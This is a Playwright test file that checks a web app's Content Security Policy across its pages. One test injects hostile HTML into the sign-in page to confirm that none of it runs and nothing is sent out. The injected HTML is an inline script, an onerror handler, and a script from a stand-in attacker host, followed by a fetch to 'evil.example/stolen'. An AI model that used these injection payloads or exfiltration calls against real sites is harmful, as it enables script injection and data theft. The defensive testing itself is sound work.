import { expect, signInNewUser, test } from "./fixtures";

const PAGES = [
  "/",
  "/sign-in",
  "/sign-up",
  "/forgot-password",
  "/reset-password",
  "/reset-password?token=example",
  "/email-verified",
  "/signed-in",
  "/account",
  "/account/password",
  "/no-such-page",
];

const ATTACKER = "https://evil.example";

// Written into the HTML from the server, as a real injection would be.
const INJECTED = `
  <script>document.documentElement.dataset.inline = "ran"</script>
  <img src="/none" onerror="document.documentElement.dataset.handler = 'ran'">
  <script src="${ATTACKER}/script.js"></script>`;

test("every page works within the policy", async ({ page, baseURL }) => {
  const violations: string[] = [];
  page.on("console", (message) => {
    if (message.text().includes("Content Security Policy")) {
      violations.push(`${page.url()}: ${message.text()}`);
    }
  });
  await signInNewUser(page.request, baseURL!);

  for (const path of PAGES) {
    await page.goto(path, { waitUntil: "networkidle" });
    await expect(page.getByRole("heading", { level: 1 })).toBeVisible();
  }

  expect(violations).toEqual([]);
});

test("injected scripts neither run nor send data out", async ({ page }) => {
  await page.route(`${ATTACKER}/**`, (route) =>
    route.fulfill({
      contentType: "text/javascript",
      headers: { "access-control-allow-origin": "*" },
      body: 'document.documentElement.dataset.external = "ran"',
    }),
  );
  await page.route("**/sign-in", async (route) => {
    const response = await route.fetch();
    const html = await response.text();
    await route.fulfill({
      response,
      body: html.replace("</body>", `${INJECTED}</body>`),
    });
  });

  await page.goto("/sign-in", { waitUntil: "networkidle" });

  await expect(page.locator('img[src="/none"]')).toBeAttached();
  const attacks = await page.evaluate(async (url) => {
    const isSent = await fetch(url).then(
      () => true,
      () => false,
    );
    return { ran: { ...document.documentElement.dataset }, isSent };
  }, `${ATTACKER}/stolen`);
  expect(attacks).toEqual({ ran: {}, isSent: false });
});
